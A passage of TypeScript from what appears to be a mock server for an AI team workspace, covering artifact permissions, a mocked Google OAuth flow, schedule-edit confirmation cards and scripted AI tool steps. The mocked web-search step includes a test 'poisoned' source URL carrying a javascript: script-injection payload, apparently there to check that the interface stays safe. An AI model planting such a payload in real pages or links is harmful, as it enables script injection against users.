    if (d.userId !== c.user.id && !this.editGrant(d.path, c.user)) fail('forbidden', 403, undefined, undefined, { reason: 'read_only' })
    if (d.kind !== 'document' || !d.versions[d.versions.length - 1]!.doc) fail('conflict', 409, undefined, undefined, { reason: 'not_document' })
    return d
  }
  /** a folder share above the artifact's file lets the person in, view only; never a confidential one
   * (server/src/artifacts/store.ts folderShareOpens) */
  folderGrantOpens(d: MockArtifactDoc, u: User): boolean {
    if (d.confidential || u.role === 'guest') return false
    const parts = d.path.split('/')
    for (let n = parts.length - 1; n >= 3; n--) {
      const dir = parts.slice(0, n).join('/')
      if (!this.folderPaused.has(dir) && this.grantedFile(dir, u)) return true
    }
    return false
  }
  editView(e: MockArtifactEdit, viewer: string, position: number | null) {
    const u = this.users.find((x) => x.id === e.userId)
    const mine = e.userId === viewer
    return { id: e.id, status: e.status, mine, askedBy: u ? { id: u.id, name: u.name } : null, request: mine ? e.request : null, position, version: e.version, reply: mine ? e.reply : null, error: e.error, createdAt: e.createdAt }
  }
  /** a comment as the caller sees it (server/src/artifacts/comments.ts view) */
  commentView(d: MockArtifactDoc, x: MockArtifactComment, viewer: User) {
    const person = (id: string | null) => { const u = id ? this.users.find((y) => y.id === id) : null; return u ? { id: u.id, name: u.name } : null }
    const editor = d.userId === viewer.id || this.editGrant(d.path, viewer)
    const e = x.editId ? d.edits?.find((y) => y.id === x.editId) : null
    return { id: x.id, version: x.version, page: x.page, slot: x.slot, slotLabel: x.slotLabel, author: person(x.authorId), body: x.body, mentions: x.mentions.map(person).filter((y): y is { id: string; name: string } => !!y), resolved: x.resolved ? { by: person(x.resolved.by), at: x.resolved.at } : null, applied: e ? { editId: e.id, status: e.status, version: e.version } : null, mine: x.authorId === viewer.id, canResolve: x.authorId === viewer.id || editor, canDelete: x.authorId === viewer.id || editor, createdAt: x.createdAt }
  }
  /** the blocks of a version: each slide's title (the mock's slides carry one), labelled with its words only (server
   * comments.ts shownBlocks: never the field name) */
  commentBlocks(d: MockArtifactDoc, version: number) {
    const v = d.versions[version - 1]
    return (v?.slides ?? []).map((html, i) => ({ page: i, slot: `slides/${i}/slots/title`, label: (/<h1>([^<]*)<\/h1>/.exec(html)?.[1] ?? '').slice(0, 48) }))
  }
  /** the artifact opens for this person (its maker, or a grant; never a guest by a grant) */
  docOpensFor(d: MockArtifactDoc, u: User) {
    return d.userId === u.id || (u.role !== 'guest' && (this.grantedFile(d.path, u) || this.folderGrantOpens(d, u)))
  }
  /** the next waiting edit starts when none runs; after artifactEditMs it saves a version (the first slide's title: the request) */
  pumpEdits(d: MockArtifactDoc) {
    const edits = d.edits ?? []
    if (edits.some((e) => e.status === 'running')) return
    // someone typing in the edit mode holds it: the request waits (server/src/artifacts/edit-session.ts pump)
    if ([...(d.holds ?? new Map<string, number>()).values()].some((u) => u > Date.now())) return
    const next = edits.find((e) => e.status === 'queued')
    if (!next) return
    next.status = 'running'
    setTimeout(() => {
      if (!this.artifactDocs.includes(d) || next.status !== 'running') return
      const u = this.users.find((x) => x.id === next.userId)
      const last = d.versions[d.versions.length - 1]!
      // (an applied comment's request: its words after the line that says where it points)
      const quoted = /\n---\n([\s\S]*)\n---$/.exec(next.request)?.[1]
      const title = (quoted ?? next.request).replace(/[<>&"]/g, ' ').slice(0, 60)
      const fromComment = next.commentBy ? this.users.find((x) => x.id === next.commentBy) : null
      // a document: its first heading takes the request (as the slides' cover title does)
      const doc = last.doc ? last.doc.map((b, i) => (i === 0 ? { ...b, fields: b.fields.map((x) => ({ ...x, value: title.trim() || x.value })) } : b)) : undefined
      d.versions.push({ version: d.versions.length + 1, messageId: null, askedBy: u ? { id: u.id, name: u.name } : null, request: quoted ?? next.request, restoredFrom: null, createdAt: now(), slides: doc ? [mockDocPage(d.title, doc)] : [mockSlidePage(d.title, title, 0), ...last.slides.slice(1)], ...(doc ? { doc } : {}), all: true, ...(fromComment ? { fromComment: { id: fromComment.id, name: fromComment.name } } : {}) })
      next.status = 'done'
      next.version = d.versions.length
      // in the language of the request, as the real edit turn answers (artifacts/edit-session.ts)
      next.reply = /[가-힣]/.test(next.request) ? '표지 제목을 바꿨어요.' : 'Changed the cover title.'
      this.pumpEdits(d)
    }, this.artifactEditMs)
  }
  stubDownload(id: string, key: string, ext: string, type: string) {
    const a = this.artifacts.find((x) => x.id === id && x.key === key) ?? fail('not_found', 404)
    return new Response(`mock ${ext}`, { headers: { 'content-type': type, 'content-disposition': `attachment; filename*=UTF-8''${encodeURIComponent(`${a.title ?? key}.${ext}`)}` } })
  }

  deletionOf(u: User) {
    if (u.role === 'owner') return { state: 'owner' as const, requestedAt: null, dueAt: null, auditDays: 90 }
    const at = this.deletionRequests.get(u.id)
    return at ? { state: 'pending' as const, requestedAt: at, dueAt: deletionDue(at), auditDays: 90 } : { state: 'none' as const, requestedAt: null, dueAt: null, auditDays: 90 }
  }

  startSession(u: User) {
    const token = uuidv7()
    this.sessions.set(token, u.id)
    return `${DEV_SESSION_COOKIE}=${token}; Path=/; HttpOnly; SameSite=Lax`
  }

  userOf(req: Request): User | null {
    const token = this.sessionTokenOf(req)
    const id = token ? this.sessions.get(token) : undefined
    return this.users.find((u) => u.id === id && u.status === 'active') ?? null
  }
  sessionTokenOf(req: Request): string | null {
    return (req.headers.get('cookie') ?? '').match(new RegExp(`${DEV_SESSION_COOKIE}=([^;]+)`))?.[1] ?? null
  }

  /** Sign in with Google's start (server/src/auth/google-login.ts begin): a flow, the browser's binding cookie and
   * Google's address, which comes back to this server's Drive callback address */
  googleStart(req: Request, intent: 'signin' | 'connect' | 'setup' | 'join', who: { userId: string; session: string | null } | null, next: string | null, signUp?: MockSignUp) {
    const g = this.googleLogin
    if (g.client !== 'here') fail('unavailable', 503, serverMsg('googleSignInOff', this.localeOf(req)))
    const token = () => (uuidv7() + uuidv7()).replace(/-/g, '').slice(0, 43)
    const state = token(), binding = token()
    // a person's earlier connect still open goes, like the server
    if (who) for (const [k, f] of g.flows) if (f.userId === who.userId && !f.used) g.flows.delete(k)
    g.flows.set(state, { intent, userId: who?.userId ?? null, session: who?.session ?? null, next, binding, used: false, signUp })
    const url = new URL('https://accounts.google.com/o/oauth2/v2/auth')
    for (const [k, v] of Object.entries({ client_id: 'mock-client.apps.googleusercontent.com', redirect_uri: `${new URL(req.url).origin}/api/integrations/google-drive/callback`, response_type: 'code', scope: 'openid email profile', state, nonce: token(), code_challenge: token(), code_challenge_method: 'S256', prompt: 'select_account' })) url.searchParams.set(k, v)
    return { cookie: `mycel-dev-gsi=${binding}; Path=/; HttpOnly; SameSite=Lax; Max-Age=600`, body: { url: url.href } }
  }

  /** Google's return to the Drive callback address (server/src/auth/google-login.ts finishGoogle): sign in or connect,
   * then to the page that says how it went. Google's account is `googleLogin.account`, matched by its sub only. */
  googleReturn(req: Request, url: URL): Response {
    const g = this.googleLogin
    const f = g.flows.get(url.searchParams.get('state') ?? '')!
    // a sign-up comes back to its own page, never with a token (server/src/auth/google-login.ts backTo)
    const back = (result: string) => (f.intent === 'connect' ? `/settings/security?google=${result}` : f.intent === 'setup' ? `/setup?google=${result}` : f.intent === 'join' ? `${f.next}?google=${result}` : `/login?google=${result}${f.next ? `&next=${encodeURIComponent(f.next)}` : ''}`)
    const headers = new Headers({ 'cache-control': 'no-store' })
    headers.append('set-cookie', 'mycel-dev-gsi=; Path=/; HttpOnly; SameSite=Lax; Max-Age=0')
    const go = (to: string) => { headers.set('location', to); return new Response(null, { status: 302, headers }) }
    const binding = (req.headers.get('cookie') ?? '').match(/mycel-dev-gsi=([^;]+)/)?.[1]
    if (binding !== f.binding || f.used) return go(back('expired'))
    f.used = true
    const error = url.searchParams.get('error')
    if (error) return go(back(error === 'access_denied' ? 'cancelled' : 'failed'))
    const a = g.account
    const holder = [...g.linked].find(([, x]) => x.sub === a.sub)
    if (f.intent === 'connect' && f.next === '/admin/sign-in') {
      // "Try it": a page that names the Google account and the domain list's answer, signing nobody in (tryPage)
      const list = this.settings.googleSignInDomains ?? []
      const ok = !list.length || (!!a.hd && list.includes(a.hd))
      headers.set('content-type', 'text/html; charset=utf-8')
      return new Response(`<!doctype html><main><h1 data-testid="google-try-title">${ok ? 'Google sign-in works' : "This account wouldn't get in"}</h1><p role="status">${ok ? `Works: ${a.email}. Nobody was signed in.` : `Google answered for ${a.email}, but this team only lets in Google Workspace accounts from ${list.join(', ')}. Nobody was signed in.`}</p><a href="/admin/sign-in" data-testid="google-try-back">Back to Sign-in methods</a></main>`, { status: 200, headers })
    }
    if (f.intent === 'connect') {
      const u = this.userOf(req)
      if (!u || u.id !== f.userId || this.sessionTokenOf(req) !== f.session || u.mustChangePassword) return go(back('expired'))
      if (holder && holder[0] !== u.id) return go(back('in_use'))
      g.linked.set(u.id, { sub: a.sub, email: a.email, connectedAt: holder?.[1].connectedAt ?? now(), lastUsedAt: holder?.[1].lastUsedAt ?? null })
      return go(back('connected'))
    }
    // a sign-up (server/src/auth/google-signup.ts): the account, or why not; a Google account already someone's here
    // signs that person in below, with nothing used up
    if ((f.intent === 'setup' || f.intent === 'join') && !(f.intent === 'join' && holder)) {
      const made = this.googleSignUp(f.signUp!, a)
      if (typeof made === 'string') return go(back(made))
      g.linked.set(made.id, { sub: a.sub, email: a.email, connectedAt: now(), lastUsedAt: now() })
      made.lastSeenAt = now()
      headers.append('set-cookie', this.startSession(made))
      return go(f.intent === 'setup' ? f.next ?? '/' : '/')
    }
    const u = holder ? this.users.find((x) => x.id === holder[0]) : undefined
    if (!u || u.role === 'guest') return go(back('not_connected'))
    if (u.status !== 'active') return go(back('account_off'))
    if (u.mustChangePassword) return go(back('password_first'))
    holder![1].lastUsedAt = now()
    u.lastSeenAt = now()
    headers.append('set-cookie', this.startSession(u))
    // a sign-up's `next` is the page it started from, never where a sign-in goes
    return go(f.intent === 'signin' ? f.next ?? '/' : '/')
  }

  /** Google's return of a sign-up (server/src/auth/google-signup.ts signUpReturn): the account made with no password,
   * or why not. The owner's username comes from the Google address, their name from Google. */
  googleSignUp(s: MockSignUp, a: { sub: string; email: string; name?: string }): User | 'gone' | 'username_taken' | 'full' {
    const taken = (n: string) => this.users.some((u) => u.username.toLowerCase() === n.toLowerCase())
    // a user id from a username, like server/src/auth/users.ts deriveUserId (a "." is no id character)
    const idOf = (n: string) => n.toLowerCase().replace(/[^a-z0-9_-]+/g, '-').replace(/^[-_]+|[-_]+$/g, '') || 'user'
    // a free username from the Google address, like server/src/auth/users.ts usernameFromEmail ("+tag" dropped, -2, -3, ...)
    const fromEmail = (fallback: string) => {
      let base = a.email.split('@')[0]!.split('+')[0]!.replace(/[^A-Za-z0-9._-]+/g, '').toLowerCase()
      if (base.length < 2) base = fallback
      if (!taken(base)) return base
      for (let i = 2; ; i++) if (!taken(`${base}-${i}`)) return `${base}-${i}`
    }
    if (s.kind === 'setup') {
      if (!this.setupNeeded) return 'gone'
      this.setupNeeded = false
      this.settings.teamName = s.teamName
      this.settings.defaultLocale = s.locale
      if (s.timeZone) this.settings.timeZone = s.timeZone
      const base = fromEmail('owner')
      const u = this.addUser({ id: idOf(base) || 'owner', username: base, name: a.name ?? base, role: 'owner', groupIds: [], email: a.email }, '')
      this.files.set('users', { type: 'folder', mtime: now() })
      const at = now()
      this.welcome ??= this.welcomeSaved({ startedAt: at, updatedAt: at, teamType: null, steps: { profile: null, result: null, skills: null, files: null, tools: null, invite: null }, resultChatId: null, inviteShownAt: null, site: s.site, dismissedAt: null, finishedAt: null }, at)
      return u
    }
    const username = s.username ?? fromEmail('member')
    const name = s.name ?? a.name ?? username
    if (taken(username)) return 'username_taken'
    if (s.kind === 'invite') {
      const i = this.invites.find((x) => x.token === s.token && !x.usedAt)
      if (!i || (i as { deadReason?: string }).deadReason) return 'gone'
      const u = this.addUser({ id: idOf(username), username, name, role: i.role, groupIds: i.groupIds, localeChoice: s.locale, email: a.email }, '')
      i.usedAt = now()
      i.usedBy = { id: u.id, name: u.name }
      return u
    }
    const l = this.teamLink?.token === s.token ? this.teamLink : null
    if (!l || l.uses >= l.maxUses) return 'gone'
    const u = this.addUser({ id: idOf(username), username, name, role: 'member', groupIds: l.groupIds, localeChoice: s.locale, email: a.email }, '')
    l.uses++
    return u
  }

  /** the language of a request's words: the page's header, else the team default */
  localeOf(req: Request): Locale {
    return Locale.safeParse(req.headers.get(LOCALE_HEADER)).data ?? this.settings.defaultLocale
  }

  branchInfo(m: Message): Message['branch'] {
    const sibs = this.messages.filter((x) => x.chatId === m.chatId && x.parentId === m.parentId && x.role === m.role)
    return { index: sibs.findIndex((x) => x.id === m.id), count: sibs.length, siblingIds: sibs.map((x) => x.id) }
  }
  view(m: Message): Message {
    return { ...m, branch: this.branchInfo(m) }
  }
  activeLeaf = new Map<string, string>()
  path(chatId: string): Message[] {
    const leaf = this.activeLeaf.get(chatId)
    const out: Message[] = []
    let cur = leaf ? this.messages.find((m) => m.id === leaf) : undefined
    while (cur) {
      out.unshift(this.view(cur))
      const pid: string | null = cur.parentId
      cur = pid ? this.messages.find((m) => m.id === pid) : undefined
    }
    return out
  }
  newestLeafUnder(id: string): string {
    let cur = id
    for (;;) {
      const kids = this.messages.filter((m) => m.parentId === cur)
      if (!kids.length) return cur
      cur = kids[kids.length - 1]!.id
    }
  }

  message(o: Partial<Message> & Pick<Message, 'chatId' | 'role' | 'parentId'>): Message {
    const m: Message = { id: uuidv7(), author: null, content: '', attachments: [], steps: [], status: 'done', error: null, turnId: null, engine: null, model: null, files: null, usage: null, createdAt: now(), branch: { index: 0, count: 1, siblingIds: [] }, ...o }
    this.messages.push(m)
    return m
  }

  /** The edit card of a scheduled task (server/src/tools/schedules.ts scheduleCard, mode 'edit'), in Korean. */
  scheduleEditRequest(x: Schedule, b: { title: string; prompt: string; repeat: Schedule['repeat']; time: string; weekday?: number | null; weekdays?: number[] | null; day?: number | 'last' | null; date?: string | null; everyMinutes?: number | null; cron?: string | null; projectId: string | null; saveFolder?: string | null; saveSources?: string[] }) {
    if (x.templateId) throw new Fail('conflict', 409, '이 예약 작업은 이 방법으로 바꿀 수 없어요. 화면을 새로 고친 뒤 다시 해 주세요.', undefined, { reason: 'schedule_template' })
    const bad: Record<string, string> = {}
    if (!b.title.trim() || b.title.trim().length > 80) bad['body.title'] = '이 칸을 확인해 주세요.'
    if (b.prompt.trim().length < 3) bad['body.prompt'] = '이 칸을 확인해 주세요.'
    if (Object.keys(bad).length) fail('validation', 400, '예약 작업을 확인해 주세요. 제목은 1–80자, 지시문은 3–4,000자로 쓰고 일정(시각, 요일, 날짜)을 골라 주세요.', bad)
    if (b.repeat === 'once' && (!b.date || b.date < now().slice(0, 10))) fail('validation', 400, '그 시각은 이미 지났어요. 앞으로의 날짜와 시각을 골라 주세요.', { 'body.date': '그 시각은 이미 지났어요. 앞으로의 날짜와 시각을 골라 주세요.' })
    const project = b.projectId ? this.projects.find((p) => p.id === b.projectId) ?? fail('validation', 400, '그 프로젝트를 찾을 수 없거나 열 수 없어요.', { 'body.projectId': 'not found' }) : null
    const days = ['일요일', '월요일', '화요일', '수요일', '목요일', '금요일', '토요일']
    // the kinds of server/src/chat/schedule-timing.ts too: several weekdays, the last day, every N minutes, cron
    const when = b.repeat === 'once' ? `${b.date} ${b.time}에 한 번` : b.repeat === 'daily' ? `매일 ${b.time}` : b.repeat === 'weekdays' ? `평일(월–금) ${b.time}`
      : b.repeat === 'weekly' ? `매주 ${(b.weekdays?.length ? b.weekdays : [b.weekday ?? 0]).map((d) => days[d]).join(' 및 ')} ${b.time}`
      : b.repeat === 'interval' ? `${b.date} ${b.time}부터 ${b.everyMinutes}분마다` : b.repeat === 'cron' ? `반복 일정(cron) "${b.cron}"`
      : b.day === 'last' ? `매월 마지막 날 ${b.time}` : `매월 ${b.day}일 ${b.time}`
    const urls = [...new Set(b.prompt.match(/https?:\/\/[^\s<>"')]+/g) ?? [])]
    const long = urls.filter((u) => new URL(u).search.length - 1 > 200), opens = urls.filter((u) => !long.includes(u))
    const lines = [`예약 작업을 이렇게 바꿀까요? 예약 작업은 아무도 지켜보지 않을 때 아래 지시문을 그대로 실행해요. 지시문과 주소를 확인해 주세요.\n\n제목: ${b.title.trim()}\n일정: ${when}${project ? `\n프로젝트: ${project.name}` : ''}`]
    if (opens.length) lines.push(`실행할 때마다 아래 주소 ${opens.length}개는 묻지 않고 열어요. 주소에 내용을 실어 밖으로 보낼 수도 있으니 주소 전체를 확인해 주세요.`)
    if (long.length) lines.push(`주소 뒤에 긴 내용(200자 넘는 쿼리)이 붙은 아래 주소 ${long.length}개는 실행 때 열지 않아요(강조 표시). 이런 주소는 늘 사람이 확인해야 하는데, 실행 중에는 확인할 사람이 없어요.`)
    // the save folder and its places (server/src/chat/schedule-scope.ts), as the edit keeps them
    const folder = b.saveFolder === undefined ? x.saveFolder ?? null : b.saveFolder
    const kept = (x.saveSources ?? []).filter((y) => !b.saveSources || b.saveSources.includes(y.key))
    const placeName = (y: NonNullable<Schedule['saveSources']>[number]) => (y.kind === 'mine' ? '내 폴더' : y.kind === 'room' ? `#${y.name} 대화` : y.kind === 'root' ? '팀 폴더 맨 위' : `${y.name}/`)
    if (folder) lines.push(`새 파일 저장: ${folder} (지금 ${x.saveReaders ?? 30}명이 볼 수 있어요).${kept.length ? ` 넣어도 되는 내용: ${kept.map(placeName).join(', ')}` : ''}`)
    if (x.personalSends?.length) lines.push(`보낼 수 있는 곳: ${x.personalSends.map((y) => `${y.name} · ${y.pins.map((q) => `'${q}'`).join(', ')}`).join('; ')}`)
    const details = [{ label: '지시문', text: b.prompt.trim() }]
    if (opens.length) details.push({ label: '실행 때 묻지 않고 여는 주소', text: opens.join('\n') })
    if (long.length) details.push({ label: '실행 때 열지 않는 주소(긴 쿼리)', text: long.join('\n'), marks: long.map((u) => new URL(u).search) } as never)
    const key = JSON.stringify([b.title.trim(), b.prompt.trim(), b.repeat, b.time, b.weekday ?? null, b.weekdays ?? null, b.day ?? null, b.date ?? null, b.everyMinutes ?? null, b.cron ?? null, b.projectId, folder, kept.map((y) => y.key)])
    const sends = !!x.personalSends?.length
    return { kind: 'ask_user' as const, origin: 'server' as const, requestId: `schedule-edit-${x.id}-${Bun.hash(key).toString(36)}`, allowText: false, multiple: false,
      question: lines.join('\n\n'), options: sends ? [{ label: '바꾸기(연결 서비스에 보내기 허용)', value: 'save_write' }, { label: '바꾸기(연결 서비스에는 보내지 않음)', value: 'save' }, { label: '바꾸지 않기', value: 'cancel' }] : [{ label: '바꾸기', value: 'save' }, { label: '바꾸지 않기', value: 'cancel' }], details }
  }

  /** "devqueue": box_shell on srt waits in the team queue (Step.devEnvRun, server/src/devenv/srt/queue.ts): #2 in line,
   * then #1, then it starts; GET /api/dev-env/runs gives the live place and POST .../stop cancels it. "slow": each place
   * holds 4 s; "devqueuefull": it waits too long and ends with the dev environment full; "devqueuejob": a job that
   * waits (#1) after the answer ends. */
  async devQueueTurn(chatId: string, user: User, prompt: string, assistant: Message, pub: (ev: ServerEventInput) => void, step: (s: Partial<Step> & Pick<Step, 'id' | 'kind' | 'label'>) => Step) {
    this.devEnv ??= {}
    const srt = (this.devEnv.srt ??= { running: [], waiting: [] })
    const id = `dq-${assistant.id.slice(-8)}`
    const by = { id: user.id, name: user.name }
    if (/devqueuejob/i.test(prompt)) {
      // a job: the call returns at once, queued #1; it stays in line after the answer
      srt.waiting = [...srt.waiting, { id, kind: 'job', name: 'render', by, startedAt: now(), runAt: null, position: 1, memoryMiB: null, lastLine: '', chatId, projectId: null }]
      const j = step({ id: 'q1', kind: 'tool', tool: 'box_shell', label: 'box_shell npx remotion render', status: 'ok', endedAt: now(), devEnvRun: { id, kind: 'job', state: 'waiting', position: 1 } })
      assistant.steps = [...assistant.steps.filter((y) => y.id !== j.id), j]
      pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: j } })
      return
    }
    if (/devqueueproject/i.test(prompt)) {
      // a command that waits for another command of the same project: a plain line, no place in line, no Cancel; it is not in the runs list
      const q = step({ id: 'q1', kind: 'tool', tool: 'box_shell', label: 'box_shell npm run build', devEnvRun: { id, kind: 'command', state: 'waiting', position: null, why: 'project' } })
      assistant.steps = [...assistant.steps.filter((y) => y.id !== q.id), q]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: q } })
      await sleep(3000)
      const done = { ...q, status: 'ok' as const, endedAt: now(), devEnvRun: { id, kind: 'command' as const, state: 'started' as const, position: null } }
      assistant.steps = [...assistant.steps.filter((y) => y.id !== q.id), done]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: done } })
      return
    }
    srt.waiting = [...srt.waiting.filter((r) => r.id !== id), { id, kind: 'command', name: 'npm run build', by, startedAt: now(), runAt: null, position: 2, memoryMiB: null, lastLine: '', chatId, projectId: null }]
    const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
    const q = step({ id: 'q1', kind: 'tool', tool: 'box_shell', label: 'box_shell npm run build', devEnvRun: { id, kind: 'command', state: 'waiting', position: 2 } })
    put(q)
    const hold = /slow/i.test(prompt) ? 4000 : 1500
    const waiting = () => srt.waiting.find((r) => r.id === id)
    for (const place of [2, 1]) {
      const e = waiting()
      if (e) e.position = place
      for (let t = 0; t < hold && waiting() && !this.stopped.has(assistant.turnId!); t += 50) await sleep(50)
    }
    const cancelled = !waiting()
    srt.waiting = srt.waiting.filter((r) => r.id !== id)
    const end = cancelled ? 'cancelled' as const : /devqueuefull/i.test(prompt) ? 'expired' as const : 'started' as const
    put({ ...q, status: end === 'started' ? 'ok' : 'error', endedAt: now(), devEnvRun: { id, kind: 'command', state: end, position: null } })
  }

  /** The scripted AI. */
  async runTurn(chatId: string, user: User, prompt: string, assistant: Message) {
    const turnId = assistant.turnId!
    const gen = this.generation
    const pub = (ev: ServerEventInput) => {
      if (gen !== this.generation) throw new Error('mock was reset')
      this.publish(ev)
    }
    const slow = /slow/i.test(prompt)
    const step = (s: Partial<Step> & Pick<Step, 'id' | 'kind' | 'label'>): Step => ({ status: 'running', startedAt: now(), endedAt: null, ...s })
    await sleep(60)
    while ((this.queuePositions.get(chatId) ?? 0) > 0 && !this.stopped.has(turnId)) {
      if (gen !== this.generation) return
      await sleep(20)
    }
    this.queuePositions.delete(chatId)
    pub({ type: 'queue.position', data: { chatId, messageId: assistant.id, turnId, position: 0, epoch: this.epoch, revision: ++this.queueRevision } })
    const s1 = step({ id: 's1', kind: 'tool', tool: 'grep', label: 'grep "plan" in marketing/' })
    assistant.steps = [s1]
    pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: s1 } })
    await sleep(80)
    const s1done = { ...s1, status: 'ok' as const, endedAt: now() }
    assistant.steps = [s1done]
    pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: s1done } })
    if (/search/i.test(prompt)) {
      const s2 = step({ id: 's2', kind: 'web_search', tool: 'WebSearch', label: 'Web search "team ax"', status: 'ok', endedAt: now(), sources: [{ title: 'Example result', url: 'https://example.com/a' }, { title: 'Poisoned result', url: 'javascript:top.document.title="pwned-search"' }] })
      assistant.steps = [...assistant.steps, s2]
      pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: s2 } })
    }
    if (/plainsteps/i.test(prompt)) {
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const done = { status: 'ok' as const, endedAt: now() }
      put(step({ id: 'p1', kind: 'tool', tool: 'engine', label: stepText('engineOffDefault', 'ko', { from: 'Claude Code', to: 'Codex' }), ...done }))
      put(step({ id: 'p2', kind: 'tool', tool: 'refusal', label: stepText('refusedRetry', 'ko', { model: 'claude-opus-4' }), ...done }))
      put(step({ id: 'p3', kind: 'tool', tool: 'knowledge_explore', label: stepLabel('knowledge_explore', { query: '견적' }, 'ko', new Set()), ...done }))
      // a connection's steps as integrations/connections/tools.ts writes them: the tool's title, what the method does
      put(step({ id: 'p4', kind: 'tool', tool: 'my_tasks__create_task', label: 'Tasks · 할 일 만들기', ...done }))
      put(step({ id: 'p5', kind: 'tool', tool: 'api_request', label: `Tasks · ${connectionSay('methodPOST', 'ko')}`, ...done }))
      put(step({ id: 'p6', kind: 'tool', tool: 'TodoWrite', label: stepLabel('TodoWrite', {}, 'ko', new Set()), ...done }))
      put(step({ id: 'p7', kind: 'tool', tool: 'artifact', label: stepLabel('artifact', { title: '매출 차트' }, 'ko', new Set()), ...done }))
      put(step({ id: 'p8', kind: 'tool', tool: 'schedule_delete', label: stepLabel('schedule_delete', { id: '0193a1b2-c3d4-7e5f-8a9b-0c1d2e3f4a5b' }, 'ko', new Set()), ...done }))
    }
    if (/wrong-guess/i.test(prompt)) {
      // the AI guesses a file name that does not exist, then finds the right file: a failed step it got past
      // (docs/DECISIONS.md "A failed step the AI got past is not red")
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const guess = step({ id: 'g1', kind: 'tool', tool: 'read', label: '파일 읽기 · shared/company/acme-profile.md' })
      put(guess)
      await sleep(slow ? 600 : 60)
      put({ ...guess, status: 'error', endedAt: now() })
      const found = step({ id: 'g2', kind: 'tool', tool: 'glob', label: '파일 찾기 "*profile*" · shared/company/' })
      put(found)
      await sleep(slow ? 600 : 60)
      put({ ...found, status: 'ok', endedAt: now() })
      put(step({ id: 'g3', kind: 'tool', tool: 'read', label: '파일 읽기 · shared/company/acme-company-profile.md', status: 'ok', endedAt: now() }))
    }
    if (/save-fails/i.test(prompt)) {
      // the last thing the AI does, a save, fails and nothing after it works: a failure nobody got past (red)
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const save = step({ id: 'f1', kind: 'tool', tool: 'write', label: '파일 저장 · shared/company/summary.md' })
      put(save)
      await sleep(60)
      put({ ...save, status: 'error', endedAt: now() })
    }
    if (/devqueue/i.test(prompt)) await this.devQueueTurn(chatId, user, prompt, assistant, pub, step)
    if (/devpreview/i.test(prompt)) {
      // a dev server with a port (Step.devEnvRun kind server): the step's Preview button; "devpreviewgone": it stopped
      this.devEnv ??= {}
      const srt = (this.devEnv.srt ??= { running: [], waiting: [] })
      const id = `dp-${assistant.id.slice(-8)}`
      if (!/devpreviewgone/i.test(prompt)) srt.running = [...srt.running, { id, kind: 'server', name: 'web', by: { id: user.id, name: user.name }, startedAt: now(), runAt: now(), position: null, memoryMiB: 120, lastLine: '', chatId, projectId: null }]
      const x = step({ id: 'p1', kind: 'tool', tool: 'box_shell', label: 'box_shell npm run dev', status: 'ok', endedAt: now(), devEnvRun: { id, kind: 'server', state: 'started', position: null, port: 5173 } })
      assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]
      pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } })
    }
    if (/sub-agent/i.test(prompt)) {
      // a sub-agent (Claude Code's Agent tool): its sub-task step, then its own steps under it (Step.parentId)
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const a1 = step({ id: 'A1', kind: 'tool', tool: 'agent', label: '하위 작업: 계약서 비교', subtask: {} })
      put(a1)
      put(step({ id: 'c1', kind: 'tool', tool: 'read', label: '파일 읽기 · shared/contract-1.md', parentId: 'A1', status: 'ok', endedAt: now() }))
      put({ ...a1, subtask: { toolUses: 1, ms: 1200 } })
      put(step({ id: 'c2', kind: 'tool', tool: 'grep', label: '내용 검색 "수수료" · shared/', parentId: 'A1' }))
      put({ ...a1, subtask: { toolUses: 2, ms: 2400 } })
      await sleep(1500)
      put(step({ id: 'c2', kind: 'tool', tool: 'grep', label: '내용 검색 "수수료" · shared/', parentId: 'A1', status: 'ok', endedAt: now() }))
      put({ ...a1, status: 'ok', endedAt: now(), subtask: { toolUses: 2, ms: 80_400, hidden: 3 } })
    }
    // like server/src/chat/tools.ts todo_write (docs/decisions/20261118-questions-wait-and-todo-card.md): one to-do step
    // whose list moves on in place. "todolist": it ends with every item done; "todohold": it stays with the third item
    // in progress until the answer is stopped
    if (/todolist|todohold/i.test(prompt)) {
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const items = (n: number) => [
        { content: 'Read the March invoices', activeForm: 'Reading the March invoices' },
        { content: 'Add up the totals by client', activeForm: 'Adding up the totals by client' },
        { content: 'Check the totals against the bank statement', activeForm: 'Checking the totals against the bank statement' },
        { content: 'Write a one-page summary for the team and save it next to the invoices', activeForm: 'Writing the summary' },
      ].map((x, i) => ({ ...x, status: (i < n ? 'completed' : i === n ? 'in_progress' : 'pending') as 'completed' | 'in_progress' | 'pending' }))
      const todo = step({ id: 'td1', kind: 'tool', tool: 'todo_write', label: 'To-do list', status: 'ok', endedAt: now(), todos: items(0) })
      put(todo)
      await sleep(120)
      put({ ...todo, todos: items(2) })
      if (/todohold/i.test(prompt)) { while (!this.stopped.has(assistant.turnId!) && gen === this.generation) await sleep(40) }
      else { await sleep(120); put({ ...todo, todos: items(4) }) }
    }
    // like server/src/chat/turn.ts cardLater: "latecard" is a connector's send card (a mail with a team file) that waits
    // after the answer ended, its step waiting; the person's own next message closes it as not done (sendMessage below,
    // docs/decisions/20261128-stale-approval-cards.md)
    if (/latecard/i.test(prompt)) {
      const requestId = 'lc1', turnId = assistant.turnId!
      const request: TurnRequest = { kind: 'ask_user', origin: 'server', requestId, allowText: false, multiple: false, buttons: true,
